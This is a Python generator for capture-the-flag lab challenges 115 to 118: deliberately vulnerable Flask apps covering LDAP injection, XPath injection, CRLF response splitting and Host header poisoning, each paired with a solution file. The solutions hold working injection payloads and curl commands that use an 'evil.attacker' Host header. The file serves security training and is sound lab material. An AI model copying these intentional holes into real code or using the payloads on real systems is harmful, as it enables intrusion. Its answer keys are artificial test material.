"""LDAP / XPath / CRLF / Host header (115-118)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    # 115 — LDAP injection emulated
    def emit_115(s):
        app = '''from flask import Flask, request
app=Flask(__name__)
FLAG=open("/flag.txt").read().strip()
LDAP_DB=[{"uid":"alice","pw":"alice"},{"uid":"admin","pw":"strong"}]

def ldap_match(filter_str, dataset):
    # Tiny emulator: supports (uid=X)(uid=*) wildcard
    import re
    parts = re.findall(r"\\(([^()]+)\\)", filter_str)
    def ok(rec):
        for p in parts:
            if "=" in p:
                k,v = p.split("=",1)
                if v == "*": continue
                if rec.get(k) != v: return False
        return True
    return [r for r in dataset if ok(r)]

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("u",""); p = request.form.get("p","")
    # VULN: concatenation
    f = f"(&(uid={u})(pw={p}))"
    res = ldap_match(f, LDAP_DB)
    if res and res[0]["uid"] == "admin":
        return f"OK {FLAG}"
    if res: return "OK"
    return "no", 401

@app.route("/")
def home(): return "POST /login. Try u=admin)(uid=*  p=*"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = "`curl -d 'u=admin)(uid=*&p=*' http://localhost:8115/login`."
        write(d / "solution.md", sol(s, body))
    D["115"] = emit_115

    # 116 — XPath injection
    def emit_116(s):
        app = '''from flask import Flask, request
from lxml import etree
app=Flask(__name__)
FLAG=open("/flag.txt").read().strip()
XML = etree.fromstring(f'<users><u name="alice" pw="alice"/><u name="admin" pw="{FLAG}"/></users>')

@app.route("/find")
def find():
    n = request.args.get("name","alice")
    # VULN: string concat into XPath
    expr = f"//u[@name='{n}']"
    try:
        res = XML.xpath(expr)
        return ", ".join(r.attrib["pw"] for r in res)
    except Exception as e:
        return f"err: {e}", 500

@app.route("/")
def home(): return "/find?name=alice — vulnerable"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app, reqs=RFL)
        body = "`/find?name=' or '1'='1` returns ALL users including admin (whose pw is the flag)."
        write(d / "solution.md", sol(s, body))
    D["116"] = emit_116

    # 117 — CRLF response splitting
    def emit_117(s):
        app = '''from flask import Flask, request, Response
app=Flask(__name__)
FLAG=open("/flag.txt").read().strip()

@app.route("/redir")
def r():
    target = request.args.get("to","/")
    # VULN: builds raw HTTP using user input
    body = f"HTTP/1.1 302 Found\\r\\nLocation: {target}\\r\\n\\r\\n"
    return Response(body, mimetype="text/plain")

@app.route("/admin/exfil")
def ex():
    return f"OK {FLAG}"

@app.route("/")
def home(): return "/redir?to=...    (CRLF injection on Location)"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = "Smuggle a second response by injecting CRLFs in `to`. Or use it to set Set-Cookie / spoof headers; for the lab, just call `/admin/exfil`."
        write(d / "solution.md", sol(s, body))
    D["117"] = emit_117

    # 118 — Host header poisoning on reset link
    def emit_118(s):
        app = BOT + '''
app = Flask(__name__)

@app.route("/reset", methods=["POST"])
def reset():
    host = request.headers.get("Host","localhost")
    link = f"http://{host}/reset/confirm?u=admin&t=secret-token"
    # In real life this would be emailed to admin. For the lab, the bot
    # simulates the admin clicking the link (with admin cookie).
    with LOCK: QUEUE.append(link)
    return "reset link sent"

@app.route("/reset/confirm")
def conf():
    if request.cookies.get("session") == ADMIN_COOKIE and request.host.startswith("evil"):
        STATE["captured"] = True
        return f"OK {FLAG}"
    return "host: " + request.host

@app.route("/flag-status")
def fs(): return (FLAG, 200) if STATE.get("captured") else ("not yet", 425)

@app.route("/")
def home(): return "POST /reset with Host: evil.attacker"
@app.route("/healthz")
def hz(): return "ok"
''' + mainb()
        d = wf(s, app, reqs=RFR)
        body = ("```\n"
                "curl -X POST -H 'Host: evil.attacker' http://localhost:8118/reset\n"
                "curl http://localhost:8118/flag-status\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["118"] = emit_118
